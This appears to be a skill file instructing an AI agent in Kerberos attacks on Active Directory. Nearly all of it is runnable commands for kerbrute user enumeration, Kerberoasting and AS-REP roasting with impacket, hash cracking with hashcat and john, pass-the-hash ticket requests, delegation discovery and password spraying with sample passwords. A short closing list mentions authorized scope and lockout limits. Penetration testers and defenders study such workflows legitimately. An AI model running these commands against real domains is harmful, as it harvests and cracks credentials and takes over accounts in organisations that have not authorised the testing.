---
name: kerberos-enumeration
description: >
  Kerberos user enumeration (kerbrute), SPN discovery (GetUserSPNs), AS-REP
  roastable account detection, Kerberos ticket analysis, pre-authentication
  detection, domain controller identification. Use when enumerating
  Kerberos-enabled environments or discovering service accounts.
---

# Kerberos Enumeration

## Purpose

Enumerate Kerberos authentication services to discover valid domain users
without triggering lockout, identify service accounts via SPN discovery,
detect accounts vulnerable to AS-REP roasting, analyze Kerberos ticket
configurations, and map the Kerberos infrastructure. Kerberos is the primary
authentication protocol in Active Directory environments, and its enumeration
reveals service accounts, weak configurations, and credential extraction
opportunities that are central to domain compromise.

## Prerequisites

- Network access to Kerberos port (TCP 88) on domain controllers
- Tools installed: kerbrute, impacket suite (GetUserSPNs.py, GetNPUsers.py,
  getTGT.py, getST.py), nmap, rubeus (for Windows), metasploit framework,
  hashcat/john for hash cracking
- Valid domain name and DC IP addresses
- Username wordlists for user enumeration
- Optional: at least one set of valid domain credentials
- Understanding of Kerberos protocol (TGT, TGS, AS-REQ, AS-REP, TGS-REQ)

## Core Workflow

### Phase 1: Kerberos Service Discovery

Identify domain controllers and Kerberos services.

1. Scan for Kerberos services:
   ```
   nmap -p 88 --open -sV -oA kerberos-discovery <target-range>
   ```

2. Identify domain controllers via DNS SRV records:
   ```
   dig SRV _kerberos._tcp.<domain>
   dig SRV _kerberos._udp.<domain>
   ```

3. Identify KDC via DNS:
   ```
   dig SRV _kerberos-master._tcp.<domain>
   dig SRV _kpasswd._tcp.<domain>
   ```

4. Nmap Kerberos enumeration:
   ```
   nmap -p 88 --script krb5-enum-users \
     --script-args krb5-enum-users.realm='<domain>' -oN krb-enum.txt <dc-ip>
   ```

5. Verify Kerberos is responding:
   ```
   nmap -p 88 -sV <dc-ip>
   ```

6. Identify all domain controllers:
   ```
   dig SRV _ldap._tcp.dc._msdcs.<domain>
   ```

7. Test Kerberos connectivity:
   ```
   impacket-getTGT <domain>/<username>:<password> -dc-ip <dc-ip>
   ```

### Phase 2: User Enumeration via Kerberos

Discover valid domain usernames without authentication.

1. Kerbrute user enumeration:
   ```
   kerbrute userenum --dc <dc-ip> -d <domain> \
     /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -o kerbrute-users.txt
   ```

2. Kerbrute with targeted username list:
   ```
   kerbrute userenum --dc <dc-ip> -d <domain> usernames.txt
   ```

3. Nmap Kerberos user enumeration:
   ```
   nmap -p 88 --script krb5-enum-users \
     --script-args krb5-enum-users.realm='<DOMAIN>',userdb=users.txt <dc-ip>
   ```

4. Metasploit Kerberos enumeration:
   ```
   msfconsole -q -x "use auxiliary/gather/kerberos_enumusers; \
     set RHOSTS <dc-ip>; set DOMAIN <domain>; \
     set USER_FILE users.txt; run; exit"
   ```

5. Generate username formats from known names:
   ```
   # first.last
   # flast
   # firstl
   # first_last
   # first
   for name in $(cat names.txt); do
     FIRST=$(echo $name | cut -d' ' -f1 | tr '[:upper:]' '[:lower:]')
     LAST=$(echo $name | cut -d' ' -f2 | tr '[:upper:]' '[:lower:]')
     echo "${FIRST}.${LAST}"
     echo "${FIRST:0:1}${LAST}"
     echo "${FIRST}${LAST:0:1}"
     echo "${FIRST}_${LAST}"
     echo "${FIRST}"
   done | sort -u > generated-users.txt
   ```

6. Verify discovered users are valid:
   ```
   kerbrute userenum --dc <dc-ip> -d <domain> discovered-users.txt
   ```

7. Understanding Kerberos error codes for enumeration:
   - KDC_ERR_C_PRINCIPAL_UNKNOWN: User does not exist
   - KDC_ERR_PREAUTH_REQUIRED: User exists (pre-auth required)
   - KDC_ERR_CLIENT_REVOKED: Account disabled/locked
   - KDC_ERR_KEY_EXPIRED: Password expired (user exists)

### Phase 3: SPN Discovery and Kerberoasting

Discover Service Principal Names and extract service ticket hashes.

1. Enumerate SPNs with impacket:
   ```
   impacket-GetUserSPNs <domain>/<username>:<password> -dc-ip <dc-ip> -request \
     -outputfile kerberoast-hashes.txt
   ```

2. List SPNs without requesting tickets:
   ```
   impacket-GetUserSPNs <domain>/<username>:<password> -dc-ip <dc-ip>
   ```

3. Request ticket for specific SPN:
   ```
   impacket-GetUserSPNs <domain>/<username>:<password> -dc-ip <dc-ip> \
     -request-user <target-spn-user> -outputfile target-spn.txt
   ```

4. Kerbrute password spray against discovered users:
   ```
   kerbrute passwordspray --dc <dc-ip> -d <domain> \
     valid-users.txt '<password>'
   ```

5. LDAP-based SPN discovery:
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' "(&(objectclass=user)(servicePrincipalName=*))" \
     sAMAccountName servicePrincipalName
   ```

6. Find high-value Kerberoastable accounts:
   ```
   impacket-GetUserSPNs <domain>/<username>:<password> -dc-ip <dc-ip> | \
     grep -iE "admin|service|sql|exchange|backup"
   ```

7. Crack Kerberoast hashes:
   ```
   hashcat -m 13100 kerberoast-hashes.txt wordlist.txt -r rules/best64.rule
   john kerberoast-hashes.txt --wordlist=wordlist.txt
   ```

### Phase 4: AS-REP Roasting

Identify and exploit accounts without Kerberos pre-authentication.

1. Discover AS-REP roastable accounts with known users:
   ```
   impacket-GetNPUsers <domain>/<username>:<password> -dc-ip <dc-ip> \
     -request -outputfile asrep-hashes.txt
   ```

2. AS-REP roasting without credentials (using user list):
   ```
   impacket-GetNPUsers <domain>/ -dc-ip <dc-ip> \
     -usersfile valid-users.txt -no-pass -outputfile asrep-hashes.txt
   ```

3. Kerbrute for AS-REP roastable detection:
   ```
   kerbrute userenum --dc <dc-ip> -d <domain> users.txt 2>&1 | \
     grep "VALID" | grep -i "no preauth"
   ```

4. LDAP query for accounts with pre-auth disabled:
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' \
     "(&(objectclass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" \
     sAMAccountName
   ```

5. Crack AS-REP hashes:
   ```
   hashcat -m 18200 asrep-hashes.txt wordlist.txt -r rules/best64.rule
   john asrep-hashes.txt --wordlist=wordlist.txt
   ```

6. Check for AS-REP roastable service accounts:
   ```
   impacket-GetNPUsers <domain>/ -dc-ip <dc-ip> \
     -usersfile service-accounts.txt -no-pass -format hashcat
   ```

### Phase 5: Kerberos Ticket Analysis and Delegation

Analyze Kerberos tickets and delegation configurations.

1. Request a TGT to verify credentials:
   ```
   impacket-getTGT <domain>/<username>:<password> -dc-ip <dc-ip>
   ```

2. Request TGT with NTLM hash (pass-the-hash):
   ```
   impacket-getTGT <domain>/<username> -hashes :<ntlm-hash> -dc-ip <dc-ip>
   ```

3. Request service ticket:
   ```
   impacket-getST <domain>/<username>:<password> -spn <service/host> -dc-ip <dc-ip>
   ```

4. Find unconstrained delegation computers:
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' \
     "(&(objectclass=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" \
     sAMAccountName dNSHostName
   ```

5. Find constrained delegation accounts:
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' "(msDS-AllowedToDelegateTo=*)" \
     sAMAccountName msDS-AllowedToDelegateTo
   ```

6. Find resource-based constrained delegation:
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' "(msDS-AllowedToActOnBehalfOfOtherIdentity=*)" \
     sAMAccountName
   ```

7. Analyze ticket encryption types:
   ```
   impacket-GetUserSPNs <domain>/<username>:<password> -dc-ip <dc-ip> | \
     grep -i "enc_type"
   ```

8. Identify accounts supporting RC4 (weaker encryption):
   ```
   ldapsearch -x -H ldap://<dc-ip> -D '<domain>\<username>' -w '<password>' \
     -b '<base-dn>' "(&(objectclass=user)(msDS-SupportedEncryptionTypes=*))" \
     sAMAccountName msDS-SupportedEncryptionTypes
   ```

### Phase 6: Password Spraying and Credential Testing

Carefully test discovered accounts with common passwords.

1. Kerbrute password spray:
   ```
   kerbrute passwordspray --dc <dc-ip> -d <domain> \
     valid-users.txt 'Season2024!'
   ```

2. NetExec password spray:
   ```
   netexec smb <dc-ip> -u valid-users.txt -p 'Season2024!' --no-bruteforce
   ```

3. Check password policy first:
   ```
   netexec smb <dc-ip> -u <username> -p <password> --pass-pol
   ```

4. Spray with common seasonal/company passwords:
   ```
   # Check lockout threshold and observation window before spraying
   # Common patterns: Season+Year, CompanyName+Year, Welcome+#
   kerbrute passwordspray --dc <dc-ip> -d <domain> users.txt 'Spring2024!'
   ```

5. Validate cracked Kerberoast/AS-REP credentials:
   ```
   netexec smb <dc-ip> -u <cracked-user> -p '<cracked-password>'
   ```

6. Test credential across services:
   ```
   netexec smb <dc-ip> -u <user> -p '<password>'
   netexec winrm <dc-ip> -u <user> -p '<password>'
   netexec mssql <dc-ip> -u <user> -p '<password>'
   netexec rdp <dc-ip> -u <user> -p '<password>'
   ```

## Quick Reference

| Task                          | Command                                                |
|-------------------------------|--------------------------------------------------------|
| User enumeration (no creds)   | `kerbrute userenum --dc <dc> -d DOM users.txt`         |
| SPN enumeration               | `impacket-GetUserSPNs DOM/USER:PASS -dc-ip <dc>`      |
| Kerberoast hash extraction    | `impacket-GetUserSPNs DOM/USER:PASS -dc-ip <dc> -request` |
| AS-REP roasting               | `impacket-GetNPUsers DOM/ -dc-ip <dc> -usersfile users.txt` |
| Request TGT                   | `impacket-getTGT DOM/USER:PASS -dc-ip <dc>`           |
| Password spray                | `kerbrute passwordspray --dc <dc> -d DOM users.txt PASS` |
| Crack Kerberoast              | `hashcat -m 13100 hashes.txt wordlist.txt`             |
| Crack AS-REP                  | `hashcat -m 18200 hashes.txt wordlist.txt`             |
| Unconstrained delegation      | LDAP query `userAccountControl:...524288`              |
| Constrained delegation        | LDAP query `msDS-AllowedToDelegateTo`                  |
| Nmap krb enum                 | `nmap -p88 --script krb5-enum-users <dc>`              |

## Constraints

- Always operate within the authorized scope of engagement.
- Kerberos user enumeration via kerbrute does not typically trigger account
  lockout, but confirm this before large-scale enumeration.
- Password spraying must respect lockout policies; always check the policy
  first and spray below the threshold.
- Kerberoast and AS-REP hash extraction generates Kerberos traffic logged
  by domain controllers; advanced monitoring may detect this.
- Cracked credentials should be handled according to engagement rules for
  credential material.
- Delegation abuse (unconstrained, constrained, RBCD) can have broad
  impact; coordinate with the client before exploitation.
- Service ticket requests for Kerberoasting are logged as standard Kerberos
  traffic (Event ID 4769) but may be correlated.
- Keep track of password spray timing to avoid lockouts.
- RC4 ticket encryption is weaker but not all environments support AES-only.
- Document all discovered users, SPNs, roastable accounts, delegation
  configurations, and cracked credentials for the engagement report.
